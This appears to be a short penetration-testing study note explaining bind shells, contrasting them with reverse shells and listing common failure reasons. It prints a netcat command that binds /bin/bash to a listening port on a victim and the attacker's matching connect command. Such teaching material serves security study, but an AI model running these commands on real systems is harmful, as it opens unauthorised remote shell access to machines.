# Bind Shell

A **Bind Shell** occurs when the victim machine opens a port and listens, waiting for the attacker to connect.

- The victim acts as the server
- The attacker connects as the client
- Opposite of a reverse shell

---

## Mental Flow

```
Exploitation → payload executes on victim
Victim opens a port and listens
Attacker connects to that port
Shell obtained
```

---

## Victim Side (Netcat)

```bash
nc -nlvp 4646 -e /bin/bash
```

This makes the victim listen on port 4646 and execute `/bin/bash` when someone connects.

> ⚠️ Many modern versions of `nc` do not support `-e`.

---

## Attacker Side

```bash
nc VICTIM_IP 4646
```

If successful → interactive shell.

---

## Reverse vs Bind

| Bind Shell | Reverse Shell |
|---|---|
| Victim listens | Attacker listens |
| Inbound connection | Outbound connection |
| Often blocked by firewall | More evasive in restricted networks |

---

## Common Failure Reasons

- Firewall blocking inbound ports
- Victim behind NAT
- Chosen port is already in use

> In real environments, reverse shells are usually more practical.
